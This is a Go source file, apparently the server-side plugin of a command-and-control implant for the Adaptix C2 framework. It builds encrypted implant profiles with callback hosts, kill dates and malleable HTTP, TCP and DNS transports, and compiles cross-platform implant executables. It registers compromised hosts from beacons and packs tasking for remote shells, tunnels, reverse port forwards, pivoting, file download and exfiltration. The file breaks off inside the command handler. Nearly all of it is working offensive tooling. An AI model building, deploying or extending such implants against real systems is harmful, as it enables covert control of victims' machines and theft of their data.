package main

import (
	"crypto/aes"
	"crypto/cipher"
	cryptorand "crypto/rand"
	"encoding/base64"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"math/big"
	"math/rand/v2"
	"net"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"

	"github.com/Adaptix-Framework/axc2/v2"
)

type PluginAgent struct{}

const (
	openMalleableTransactionCryptoMarker    = "OMAES1"
	openMalleableTCPTransactionCryptoMarker = "OMAES3"
	openMalleableDNSTransactionCryptoMarker = "OMAES4"
)

type ExtenderAgent struct {
	Transport         string
	pendingKeyMu      sync.Mutex
	pendingAgentId    int64
	pendingSessionKey []byte
}

var (
	Ts             adaptix.Teamserver
	ModuleDir      string
	AgentWatermark string
)

func InitPlugin(ts any, moduleDir string, watermark string) adaptix.PluginAgent {
	ModuleDir = moduleDir
	AgentWatermark = watermark
	Ts = ts.(adaptix.Teamserver)
	return &PluginAgent{}
}

func (p *PluginAgent) AgentRestore(agentData adaptix.AgentData) adaptix.AgentFunctions {
	ext := &ExtenderAgent{Transport: string(agentData.CustomData)}
	return makeAgentFunctions(ext)
}

func makeAgentFunctions(ext *ExtenderAgent) adaptix.AgentFunctions {
	return adaptix.AgentFunctions{
		CreateCommand: ext.CreateCommand,
		ProcessData:   ext.ProcessData,
		Encrypt:       ext.Encrypt,
		Decrypt:       ext.Decrypt,
		PackTasks:     PackTasks,
		PivotPackData: PivotPackData,
		TunnelCB: adaptix.TunnelCallbacks{
			ConnectTCP: TunnelMessageConnectTCP,
			ConnectUDP: TunnelMessageConnectUDP,
			WriteTCP:   TunnelMessageWriteTCP,
			WriteUDP:   TunnelMessageWriteUDP,
			Pause:      TunnelMessagePause,
			Resume:     TunnelMessageResume,
			Close:      TunnelMessageClose,
			Reverse:    TunnelMessageReverse,
		},
		TerminalCB: adaptix.TerminalCallbacks{
			Start: TerminalMessageStart,
			Write: TerminalMessageWrite,
			Close: TerminalMessageClose,
		},
	}
}

func transportFromCryptoMarker(marker string) string {
	switch marker {
	case openMalleableTransactionCryptoMarker:
		return "OpenMalleableHTTP"
	case openMalleableTCPTransactionCryptoMarker:
		return "OpenMalleableTCP"
	case openMalleableDNSTransactionCryptoMarker:
		return "OpenMalleableDNS"
	default:
		return ""
	}
}

/// TUNNEL

func TunnelMessageConnectTCP(channelId int64, tunnelType int, addressType int, address string, port int) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_START_TCP, int(uint32(channelId)), tunnelType, address, port}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageConnectUDP(channelId int64, tunnelType int, addressType int, address string, port int) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_START_UDP, int(uint32(channelId)), address, port}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageWriteTCP(channelId int64, data []byte) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_WRITE_TCP, int(uint32(channelId)), len(data), data}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_DATA)
}

func TunnelMessageWriteUDP(channelId int64, data []byte) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_WRITE_UDP, int(uint32(channelId)), len(data), data}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_DATA)
}

func TunnelMessagePause(channelId int64) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_PAUSE, int(uint32(channelId))}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageResume(channelId int64) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_RESUME, int(uint32(channelId))}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TunnelMessageClose(channelId int64) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_CLOSE, int(uint32(channelId))}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CLOSE)
}

func TunnelMessageReverse(tunnelId int64, port int) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_TUNNEL_REVERSE, int(uint32(tunnelId)), port}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

/// TERMINAL

func TerminalMessageStart(terminalId int64, program string, sizeH int, sizeW int, oemCP int) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_SHELL_START, int(uint32(terminalId)), program}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CREATE)
}

func TerminalMessageWrite(terminalId int64, oemCP int, data []byte) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_SHELL_WRITE, int(uint32(terminalId)), len(data), data}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_DATA)
}

func TerminalMessageClose(terminalId int64) adaptix.TaskData {
	var packData []byte
	array := []interface{}{COMMAND_JOBS_KILL, int(uint32(terminalId))}
	packData, _ = PackArray(array)
	return adaptix.MakeProxyTask(packData, PRIORITY_TUNNEL_CLOSE)
}

////// PLUGIN AGENT

type GenerateConfig struct {
	Os            string `json:"os"`
	Arch          string `json:"arch"`
	Format        string `json:"format"`
	Sleep         string `json:"sleep"`
	Jitter        int    `json:"jitter"`
	IsKillDate    bool   `json:"is_killdate"`
	Killdate      string `json:"kill_date"`
	Killtime      string `json:"kill_time"`
	IsWorkingTime bool   `json:"is_workingtime"`
	StartTime     string `json:"start_time"`
	EndTime       string `json:"end_time"`
	DnsResolvers  string `json:"dns_resolvers"`
	DohResolvers  string `json:"doh_resolvers"`
	DnsMode       string `json:"dns_mode"`
	UserAgent     string `json:"user_agent"`
	UseProxy      bool   `json:"use_proxy"`
	ProxyType     string `json:"proxy_type"`
	ProxyHost     string `json:"proxy_host"`
	ProxyPort     int    `json:"proxy_port"`
	ProxyUsername string `json:"proxy_username"`
	ProxyPassword string `json:"proxy_password"`
	RotationMode  string `json:"rotation_mode"`
}

var (
	GoAgentDir = "src_agent_go"
)

var goBuildCommand = runBuildCommandWithEnv

var supportedGoBuildTargets = map[string]map[string]bool{
	"darwin":    {"amd64": true},
	"dragonfly": {"amd64": true},
	"freebsd":   {"386": true, "amd64": true},
	"illumos":   {"amd64": true},
	"linux":     {"386": true, "amd64": true},
	"netbsd":    {"386": true, "amd64": true},
	"openbsd":   {"386": true, "amd64": true},
	"plan9":     {"386": true, "amd64": true},
	"solaris":   {"amd64": true},
	"windows":   {"386": true, "amd64": true},
}

type rsaPublicProfile struct {
	Modulus  string
	Exponent string
}

func normalizeGoBuildTarget(targetOS string, arch string) (string, string, error) {
	goos := strings.ToLower(strings.TrimSpace(targetOS))
	if goos == "" {
		goos = "linux"
	}
	goarch := strings.ToLower(strings.TrimSpace(arch))
	switch goarch {
	case "", "x64", "amd64":
		goarch = "amd64"
	case "x86", "86", "386":
		goarch = "386"
	default:
		return "", "", fmt.Errorf("unsupported Go target architecture %q (use x64 or x86)", arch)
	}
	arches, ok := supportedGoBuildTargets[goos]
	if !ok {
		return "", "", fmt.Errorf("unsupported Go target OS %q", targetOS)
	}
	if !arches[goarch] {
		return "", "", fmt.Errorf("unsupported Go target %s/%s", goos, goarch)
	}
	return goos, goarch, nil
}

func listenerRSAPublicKey(listenerMap map[string]any) (rsaPublicProfile, error) {
	publicKey, _ := listenerMap["rsa_public_key"].(string)
	parts := strings.Split(publicKey, ":")
	if len(parts) != 2 || parts[0] == "" || parts[1] == "" {
		return rsaPublicProfile{}, errors.New("rsa_public_key must use modulus:exponent format")
	}
	modulus, ok := new(big.Int).SetString(parts[0], 10)
	if !ok || modulus.BitLen() != 4096 {
		return rsaPublicProfile{}, errors.New("rsa_public_key modulus must be a 4096-bit decimal integer")
	}
	exponent, err := strconv.Atoi(parts[1])
	if err != nil || exponent < 3 || exponent%2 == 0 {
		return rsaPublicProfile{}, errors.New("rsa_public_key exponent must be an odd integer greater than one")
	}
	return rsaPublicProfile{Modulus: modulus.String(), Exponent: strconv.Itoa(exponent)}, nil
}

func encryptAgentConfig(data []byte, key []byte) ([]byte, error) {
	if len(key) != 16 {
		return nil, errors.New("agent config AES key must be 16 bytes")
	}
	iv := make([]byte, aes.BlockSize)
	if _, err := cryptorand.Read(iv); err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	padded := pkcs7Pad(data, aes.BlockSize)
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(padded, padded)
	out := make([]byte, 0, len(iv)+len(padded))
	out = append(out, iv...)
	out = append(out, padded...)
	return out, nil
}

func pkcs7Pad(data []byte, blockSize int) []byte {
	padLen := blockSize - (len(data) % blockSize)
	out := make([]byte, len(data)+padLen)
	copy(out, data)
	for i := len(data); i < len(out); i++ {
		out[i] = byte(padLen)
	}
	return out
}

func pkcs7Unpad(data []byte, blockSize int) ([]byte, error) {
	if len(data) == 0 || len(data)%blockSize != 0 {
		return nil, errors.New("invalid PKCS7 data length")
	}
	padLen := int(data[len(data)-1])
	if padLen == 0 || padLen > blockSize || padLen > len(data) {
		return nil, errors.New("invalid PKCS7 padding")
	}
	for _, b := range data[len(data)-padLen:] {
		if int(b) != padLen {
			return nil, errors.New("invalid PKCS7 padding")
		}
	}
	return data[:len(data)-padLen], nil
}

func AESCBCEncrypt(data []byte, key []byte) ([]byte, error) {
	if len(key) != aes.BlockSize {
		return nil, errors.New("invalid AES key size")
	}
	iv := make([]byte, aes.BlockSize)
	if _, err := cryptorand.Read(iv); err != nil {
		return nil, err
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	padded := pkcs7Pad(data, aes.BlockSize)
	cipher.NewCBCEncrypter(block, iv).CryptBlocks(padded, padded)
	out := make([]byte, 0, len(iv)+len(padded))
	out = append(out, iv...)
	out = append(out, padded...)
	return out, nil
}

func AESCBCDecrypt(data []byte, key []byte) ([]byte, error) {
	if len(key) != aes.BlockSize {
		return nil, errors.New("invalid AES key size")
	}
	if len(data) < aes.BlockSize*2 || (len(data)-aes.BlockSize)%aes.BlockSize != 0 {
		return nil, errors.New("invalid AES frame size")
	}
	block, err := aes.NewCipher(key)
	if err != nil {
		return nil, err
	}
	iv := data[:aes.BlockSize]
	ciphertext := data[aes.BlockSize:]
	plain := make([]byte, len(ciphertext))
	copy(plain, ciphertext)
	cipher.NewCBCDecrypter(block, iv).CryptBlocks(plain, plain)
	return pkcs7Unpad(plain, aes.BlockSize)
}

func (p *PluginAgent) GenerateProfiles(profile adaptix.BuildProfile) ([][]byte, error) {
	var agentProfiles [][]byte

	for _, transportProfile := range profile.ListenerProfiles {

		var listenerMap map[string]any
		if err := json.Unmarshal(transportProfile.Profile, &listenerMap); err != nil {
			return nil, err
		}

		var (
			generateConfig GenerateConfig
			params         []interface{}
		)

		err := json.Unmarshal([]byte(profile.AgentConfig), &generateConfig)
		if err != nil {
			return nil, err
		}

		agentWatermark, err := strconv.ParseInt(AgentWatermark, 16, 64)
		if err != nil {
			return nil, err
		}

		kill_date := 0
		if generateConfig.IsKillDate {
			dt := generateConfig.Killdate + " " + generateConfig.Killtime
			t, err := time.Parse("02.01.2006 15:04:05", dt)
			if err != nil {
				err = errors.New("Invalid date format, use: 'DD.MM.YYYY hh:mm:ss'")
				return nil, err
			}
			kill_date = int(t.Unix())
		}

		working_time := 0
		if generateConfig.IsWorkingTime {
			t := generateConfig.StartTime + "-" + generateConfig.EndTime
			working_time, err = parseStringToWorkingTime(t)
			if err != nil {
				return nil, err
			}
		}

		sleepSeconds, err := parseDurationToSeconds(generateConfig.Sleep)
		if err != nil {
			return nil, err
		}

		lWatermark, _ := strconv.ParseInt(transportProfile.Watermark, 16, 64)

		params = append(params, int(agentWatermark))
		params = append(params, kill_date)
		params = append(params, working_time)
		params = append(params, sleepSeconds)
		params = append(params, generateConfig.Jitter)
		params = append(params, int(lWatermark))

		protocol, _ := listenerMap["protocol"].(string)
		configKey := make([]byte, 16)
		if _, err := cryptorand.Read(configKey); err != nil {
			return nil, err
		}
		transportKey := make([]byte, 16)
		copy(transportKey, configKey)
		if keyHex, _ := listenerMap["encrypt_key"].(string); keyHex != "" {
			keyBytes, err := hex.DecodeString(keyHex)
			if err != nil {
				return nil, fmt.Errorf("invalid listener encrypt_key: %w", err)
			}
			if len(keyBytes) != 16 {
				return nil, errors.New("listener encrypt_key must decode to 16 bytes")
			}
			copy(transportKey, keyBytes)
		}
		switch protocol {

		case "OpenMalleableHTTP":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}

			lines, _ := listenerMap["callback_addresses"].([]interface{})
			HostHeaderRaw, _ := listenerMap["host_header"].([]interface{})
			Ssl, _ := listenerMap["ssl"].(bool)

			var Hosts []string
			var Ports []int
			for _, i_line := range lines {
				line := strings.TrimSpace(i_line.(string))
				if line == "" {
					continue
				}
				host, portStr, _ := net.SplitHostPort(line)
				port, _ := strconv.Atoi(portStr)
				Hosts = append(Hosts, host)
				Ports = append(Ports, port)
			}
			c2Count := len(Hosts)

			var HostHeaders []string
			for _, i_line := range HostHeaderRaw {
				hh := strings.TrimSpace(i_line.(string))
				if hh != "" {
					HostHeaders = append(HostHeaders, hh)
				}
			}

			rotationMode, err := hostRotationMode(generateConfig.RotationMode, true)
			if err != nil {
				return nil, err
			}

			malleableProfileText, _ := listenerMap["malleable_profile_text"].(string)
			if malleableProfileText == "" {
				return nil, errors.New("malleable profile text is required")
			}

			params = append(params, 1)
			params = append(params, Ssl)
			params = append(params, c2Count)
			for i := 0; i < c2Count; i++ {
				params = append(params, Hosts[i])
				params = append(params, Ports[i])
			}
			params = append(params, len(HostHeaders))
			for _, hh := range HostHeaders {
				params = append(params, hh)
			}
			params = append(params, rotationMode)
			proxyType := 0
			if generateConfig.UseProxy {
				if generateConfig.ProxyType == "https" {
					proxyType = 2
				} else {
					proxyType = 1
				}
			}
			params = append(params, proxyType)
			params = append(params, generateConfig.ProxyHost)
			params = append(params, generateConfig.ProxyPort)
			params = append(params, generateConfig.ProxyUsername)
			params = append(params, generateConfig.ProxyPassword)
			params = append(params, malleableProfileText)
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		case "OpenMalleableTCP":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}

			prepend, _ := listenerMap["prepend_data"].(string)
			port, _ := listenerMap["port_bind"].(float64)

			params = append(params, prepend)
			params = append(params, int(port))
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		case "OpenMalleableDNS":
			rsaPublicKey, err := listenerRSAPublicKey(listenerMap)
			if err != nil {
				return nil, err
			}
			userAgent := generateConfig.UserAgent
			if userAgent == "" {
				userAgent = "Mozilla/5.0"
			}
			dnsParams, err := buildDNSProfileParams(generateConfig, listenerMap, userAgent)
			if err != nil {
				return nil, err
			}
			params = append(params, dnsParams...)
			params = append(params, rsaPublicKey.Modulus)
			params = append(params, rsaPublicKey.Exponent)

		default:
			return nil, fmt.Errorf("protocol %q is not supported by OpenMalleableAgentGo", protocol)
		}

		packedParams, err := PackArray(params)
		if err != nil {
			return nil, err
		}

		var profileArray []interface{}
		cryptParams, err := encryptAgentConfig(packedParams, configKey)
		if err != nil {
			return nil, err
		}
		profileArray = []interface{}{len(cryptParams), cryptParams, configKey, transportKey}
		packedProfile, err := PackArray(profileArray)
		if err != nil {
			return nil, err
		}

		profileString := ""
		for _, b := range packedProfile {
			profileString += fmt.Sprintf("\\x%02x", b)
		}
		agentProfiles = append(agentProfiles, []byte(profileString))
	}
	return agentProfiles, nil
}

func (p *PluginAgent) BuildPayload(profile adaptix.BuildProfile, agentProfiles [][]byte) ([]byte, string, error) {
	var (
		Filename string
		Payload  []byte
	)

	if len(profile.ListenerProfiles) != 1 || len(agentProfiles) != 1 {
		return nil, "", errors.New("only one listener profile is supported")
	}
	listenerProfile := profile.ListenerProfiles[0].Profile
	agentProfile := agentProfiles[0]

	var listenerMap map[string]any
	if err := json.Unmarshal(listenerProfile, &listenerMap); err != nil {
		return nil, "", err
	}

	var generateConfig GenerateConfig

	err := json.Unmarshal([]byte(profile.AgentConfig), &generateConfig)
	if err != nil {
		return nil, "", err
	}

	currentDir := ModuleDir

	protocol, _ := listenerMap["protocol"].(string)
	if protocol != "OpenMalleableHTTP" && protocol != "OpenMalleableTCP" && protocol != "OpenMalleableDNS" {
		return nil, "", fmt.Errorf("protocol %q is not supported by OpenMalleableAgentGo", protocol)
	}
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Protocol: %s, Connector: native-go", protocol))

	if generateConfig.Format == "" {
		generateConfig.Format = "Executable"
	}
	if generateConfig.Format != "Executable" && generateConfig.Format != "ELF" {
		return nil, "", errors.New("the native Go OpenMalleableAgentGo port currently supports native executable output only; Shared Object is OS-specific and excluded")
	}
	targetOS, targetArch, err := normalizeGoBuildTarget(generateConfig.Os, generateConfig.Arch)
	if err != nil {
		return nil, "", err
	}

	profileHex, err := escapedProfileToHex(agentProfile)
	if err != nil {
		return nil, "", err
	}

	tempDir, err := os.MkdirTemp("", "ax-go-*")
	if err != nil {
		return nil, "", err
	}
	defer func() { _ = os.RemoveAll(tempDir) }()

	buildSourceDir := filepath.Join(tempDir, GoAgentDir)
	if err := copyDir(filepath.Join(currentDir, GoAgentDir), buildSourceDir); err != nil {
		return nil, "", err
	}
	Filename = "agent"
	if targetOS == "windows" {
		Filename += ".exe"
	}
	buildPath := filepath.Join(tempDir, Filename)

	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Output format: %s, Target: %s/%s, Filename: %s", generateConfig.Format, targetOS, targetArch, Filename))
	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, "Building native Go payload...")

	ldflags := fmt.Sprintf("-s -w -X main.defaultTransport=%s -X main.embeddedProfileHex=%s", protocol, profileHex)
	env := map[string]string{
		"GOOS":        targetOS,
		"GOARCH":      targetArch,
		"CGO_ENABLED": "0",
		"GOWORK":      "off",
	}
	err = goBuildCommand(profile.BuilderId, buildSourceDir, env, "go", "build", "-trimpath", "-tags", "netgo", "-ldflags", ldflags, "-o", buildPath, ".")
	if err != nil {
		return nil, "", err
	}

	Payload, err = os.ReadFile(buildPath)
	if err != nil {
		return nil, "", err
	}

	_ = Ts.TsAgentBuildLog(profile.BuilderId, adaptix.BUILD_LOG_INFO, fmt.Sprintf("Payload size: %d bytes", len(Payload)))

	return Payload, Filename, nil
}

func runBuildCommandWithEnv(builderId string, workingDir string, env map[string]string, program string, args ...string) error {
	runner := exec.Command(program, args...)
	runner.Dir = workingDir
	runner.Env = envWithOverrides(os.Environ(), env)

	if builderId == "" {
		var stderr strings.Builder
		runner.Stderr = &stderr
		err := runner.Run()
		if err != nil {
			return fmt.Errorf("%v: %s", err, stderr.String())
		}
		return nil
	}

	var (
		stdoutPipe io.ReadCloser
		stderrPipe io.ReadCloser
		err        error
	)
	if stdoutPipe, err = runner.StdoutPipe(); err != nil {
		return err
	}
	if stderrPipe, err = runner.StderrPipe(); err != nil {
		return err
	}
	if err = runner.Start(); err != nil {
		return err
	}

	var stderrBuf strings.Builder
	var wg sync.WaitGroup
	wg.Add(2)

	go func() {
		defer wg.Done()
		buf := make([]byte, 1024)
		for {
			n, err := stdoutPipe.Read(buf)
			if n > 0 {
				_ = Ts.TsAgentBuildLog(builderId, adaptix.BUILD_LOG_NONE, string(buf[:n]))
			}
			if err != nil {
				break
			}
		}
	}()

	go func() {
		defer wg.Done()
		buf := make([]byte, 1024)
		for {
			n, err := stderrPipe.Read(buf)
			if n > 0 {
				stderrBuf.Write(buf[:n])
				_ = Ts.TsAgentBuildLog(builderId, adaptix.BUILD_LOG_NONE, string(buf[:n]))
			}
			if err != nil {
				break
			}
		}
	}()

	wg.Wait()
	if err = runner.Wait(); err != nil {
		return fmt.Errorf("%v: %s", err, stderrBuf.String())
	}
	return nil
}

func envWithOverrides(env []string, overrides map[string]string) []string {
	out := make([]string, 0, len(env)+len(overrides))
	for _, item := range env {
		key := item
		if idx := strings.IndexByte(item, '='); idx >= 0 {
			key = item[:idx]
		}
		if _, ok := overrides[key]; ok {
			continue
		}
		out = append(out, item)
	}
	keys := make([]string, 0, len(overrides))
	for key := range overrides {
		keys = append(keys, key)
	}
	sort.Strings(keys)
	for _, key := range keys {
		out = append(out, key+"="+overrides[key])
	}
	return out
}

func copyDir(src string, dst string) error {
	entries, err := os.ReadDir(src)
	if err != nil {
		return err
	}
	if err := os.MkdirAll(dst, 0o755); err != nil {
		return err
	}
	for _, entry := range entries {
		if entry.Name() == "dist" && entry.IsDir() {
			continue
		}
		srcPath := filepath.Join(src, entry.Name())
		dstPath := filepath.Join(dst, entry.Name())
		info, err := entry.Info()
		if err != nil {
			return err
		}
		if entry.IsDir() {
			if err := copyDir(srcPath, dstPath); err != nil {
				return err
			}
			continue
		}
		if !info.Mode().IsRegular() {
			continue
		}
		if err := copyFile(srcPath, dstPath, info.Mode().Perm()); err != nil {
			return err
		}
	}
	return nil
}

func copyFile(src string, dst string, mode os.FileMode) error {
	in, err := os.Open(src)
	if err != nil {
		return err
	}
	defer in.Close()

	out, err := os.OpenFile(dst, os.O_CREATE|os.O_WRONLY|os.O_TRUNC, mode)
	if err != nil {
		return err
	}
	defer out.Close()

	_, err = io.Copy(out, in)
	return err
}

func escapedProfileToHex(profile []byte) (string, error) {
	s := string(profile)
	if len(s) == 0 || len(s)%4 != 0 {
		return "", errors.New("invalid escaped profile length")
	}
	var out strings.Builder
	out.Grow(len(s) / 2)
	for i := 0; i < len(s); i += 4 {
		if s[i] != '\\' || s[i+1] != 'x' {
			return "", errors.New("invalid escaped profile format")
		}
		part := s[i+2 : i+4]
		if _, err := strconv.ParseUint(part, 16, 8); err != nil {
			return "", fmt.Errorf("invalid escaped profile byte %q: %w", part, err)
		}
		out.WriteString(strings.ToLower(part))
	}
	return out.String(), nil
}

func (p *PluginAgent) CreateAgent(beat []byte) (adaptix.AgentData, adaptix.AgentFunctions, error) {
	var agentData adaptix.AgentData

	packer := CreatePacker(beat)

	if false == packer.CheckPacker([]string{"int", "int", "int", "int", "word", "word", "byte", "word", "word", "int", "byte", "byte", "int", "byte", "array", "array", "array", "array", "array"}) {
		return agentData, adaptix.AgentFunctions{}, errors.New("error agentData data")
	}

	agentData.Sleep = packer.ParseInt32()
	agentData.Jitter = packer.ParseInt32()
	agentData.KillDate = int(packer.ParseInt32())
	agentData.WorkingTime = int(packer.ParseInt32())
	agentData.ACP = int(packer.ParseInt16())
	agentData.OemCP = int(packer.ParseInt16())
	agentData.GmtOffset = int(packer.ParseInt8())
	agentData.Pid = fmt.Sprintf("%v", packer.ParseInt16())
	agentData.Tid = fmt.Sprintf("%v", packer.ParseInt16())

	buildNumber := packer.ParseInt32()
	majorVersion := packer.ParseInt8()
	minorVersion := packer.ParseInt8()
	internalIp := packer.ParseInt32()
	flag := packer.ParseInt8()

	agentData.Arch = "x32"
	if (flag & 0b00000001) > 0 {
		agentData.Arch = "x64"
	}

	agentData.Elevated = false
	if (flag & 0b00000100) > 0 {
		agentData.Elevated = true
	}

	agentData.InternalIP = int32ToIPv4(internalIp)
	agentData.Os, agentData.OsDesc = GetOsVersion(majorVersion, minorVersion, buildNumber)

	agentData.SessionKey = packer.ParseBytes()
	agentData.Domain = string(packer.ParseBytes())
	agentData.Computer = string(packer.ParseBytes())
	agentData.Username = string(packer.ParseBytes())
	agentData.Process = string(packer.ParseBytes())

	transport := transportFromCryptoMarker(string(packer.buffer))
	agentData.CustomData = []byte(transport)
	ext := &ExtenderAgent{Transport: transport}
	return agentData, makeAgentFunctions(ext), nil
}

// Extender methods

func (ext *ExtenderAgent) stageSessionKey(agentId int64, sessionKey []byte) {
	if ext == nil || agentId == 0 || len(sessionKey) != 16 {
		return
	}
	keyCopy := make([]byte, len(sessionKey))
	copy(keyCopy, sessionKey)

	ext.pendingKeyMu.Lock()
	defer ext.pendingKeyMu.Unlock()
	ext.pendingAgentId = agentId
	ext.pendingSessionKey = keyCopy
}

func (ext *ExtenderAgent) pendingKey() (int64, []byte, bool) {
	if ext == nil {
		return 0, nil, false
	}
	ext.pendingKeyMu.Lock()
	defer ext.pendingKeyMu.Unlock()
	if ext.pendingAgentId == 0 || len(ext.pendingSessionKey) != 16 {
		return 0, nil, false
	}
	keyCopy := make([]byte, len(ext.pendingSessionKey))
	copy(keyCopy, ext.pendingSessionKey)
	return ext.pendingAgentId, keyCopy, true
}

func (ext *ExtenderAgent) commitPendingSessionKey() {
	agentId, sessionKey, ok := ext.pendingKey()
	if !ok {
		return
	}
	err := Ts.TsAgentUpdateDataPartial(agentId, struct {
		SessionKey *[]byte `json:"a_session_key"`
	}{SessionKey: &sessionKey})
	if err != nil {
		return
	}

	ext.pendingKeyMu.Lock()
	defer ext.pendingKeyMu.Unlock()
	if ext.pendingAgentId == agentId && len(ext.pendingSessionKey) == len(sessionKey) && string(ext.pendingSessionKey) == string(sessionKey) {
		for i := range ext.pendingSessionKey {
			ext.pendingSessionKey[i] = 0
		}
		ext.pendingAgentId = 0
		ext.pendingSessionKey = nil
	}
}

func (ext *ExtenderAgent) Encrypt(data []byte, key []byte) ([]byte, error) {
	encrypted, err := AESCBCEncrypt(data, key)
	if err != nil {
		return nil, err
	}
	if len(data) > 0 {
		ext.commitPendingSessionKey()
	}
	return encrypted, nil
}

func (ext *ExtenderAgent) Decrypt(data []byte, key []byte) ([]byte, error) {
	decrypted, err := AESCBCDecrypt(data, key)
	if err == nil {
		return decrypted, nil
	}
	_, pendingSessionKey, ok := ext.pendingKey()
	if ok {
		decrypted, pendingErr := AESCBCDecrypt(data, pendingSessionKey)
		if pendingErr == nil {
			ext.commitPendingSessionKey()
			return decrypted, nil
		}
	}
	return nil, err
}

func PackTasks(agentData adaptix.AgentData, tasks []adaptix.TaskData) ([]byte, error) {

	var packData []byte

	var (
		array []interface{}
		err   error
	)

	for _, taskData := range tasks {
		array = append(array, taskData.Data)
		array = append(array, int(taskData.TaskId))
	}

	packData, err = PackArray(array)
	if err != nil {
		return nil, err
	}

	size := make([]byte, 4)
	binary.LittleEndian.PutUint32(size, uint32(len(packData)))
	packData = append(size, packData...)

	return packData, nil
}

func PivotPackData(pivotId string, data []byte) (adaptix.TaskData, error) {
	var (
		packData []byte
		err      error = nil
	)

	id, _ := strconv.ParseInt(pivotId, 16, 64)
	array := []interface{}{COMMAND_PIVOT_EXEC, int(id), len(data), data}
	packData, _ = PackArray(array)

	taskData := adaptix.TaskData{
		TaskId: int64(rand.Uint32()),
		Type:   adaptix.TASK_TYPE_PROXY_DATA,
		Data:   packData,
		Sync:   false,
	}

	return taskData, err
}

func (ext *ExtenderAgent) CreateCommand(agentData adaptix.AgentData, args map[string]any) (adaptix.TaskData, adaptix.ConsoleMessageData, error) {
	var (
		taskData    adaptix.TaskData
		messageData adaptix.ConsoleMessageData
		err         error
	)

	command, ok := args["command"].(string)
	if !ok {
		return taskData, messageData, errors.New("'command' must be set")
	}
	subcommand, _ := args["subcommand"].(string)

	taskData = adaptix.TaskData{
		Type: adaptix.TASK_TYPE_TASK,
		Sync: true,
	}

	messageData = adaptix.ConsoleMessageData{
		Status: adaptix.MESSAGE_INFO,
		Text:   "",
	}
	messageData.Message, _ = args["message"].(string)

	var array []interface{}

	switch command {

	case "cat":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_CAT, path}

	case "cd":
		var path string
		path, err = adaptix.GetStringArg(args, "path")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_CD, path}

	case "cp":
		var src string
		var dst string
		src, err = adaptix.GetStringArg(args, "src")
		if err != nil {
			goto RET
		}
		dst, err = adaptix.GetStringArg(args, "dst")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_COPY, src, dst}

	case "download":
		var path string
		path, err = adaptix.GetStringArg(args, "file")
		if err != nil {
			goto RET
		}
		array = []interface{}{COMMAND_DOWNLOAD, path}

	case "exfil":
		var fid string
		var fileId int64

		fid, err = adaptix.GetStringArg(args, "file_id")
		if err != nil {
			goto RET
		}
		fileId, err = strconv.ParseInt(fid, 16, 64)
		if err != nil {
			goto RET
		}

		if subcommand == "cancel" {
			array = []interface{}{COMMAND_EXFIL, adaptix.TRANSFER_STATE_CANCELED, int(fileId)}
		} else if subcommand == "stop" {
			array = []interface{}{COMMAND_EXFIL, adaptix.TRANSFER_STATE_STOPPED, int(fileId)}
		} else if subcommand == "start" {
			array = []interface{}{COMMAND_EXFIL, adaptix.TRANSFER_STATE_RUNNING, int(fileId)}
		} else {
			err = errors.New("subcommand must be 'cancel', 'start' or 'stop'")
			goto RET
		}

	case "getuid":
		err = errors.New("getuid is excluded from OpenMalleableAgentGo because user discovery is not platform-neutral in the Go standard library")
		goto RET

	case "helloworld":
		array = []interface{}{COMMAND_HELLOWORLD}

	case "rotatekey":
		array = []interface{}{COMMAND_ROTATEKEY}

	case "beacon_config":
		if subcommand == "list" {
			array = []interface{}{COMMAND_BC_HOSTS, 1}

		} else if subcommand == "add" {
			var hostArg string
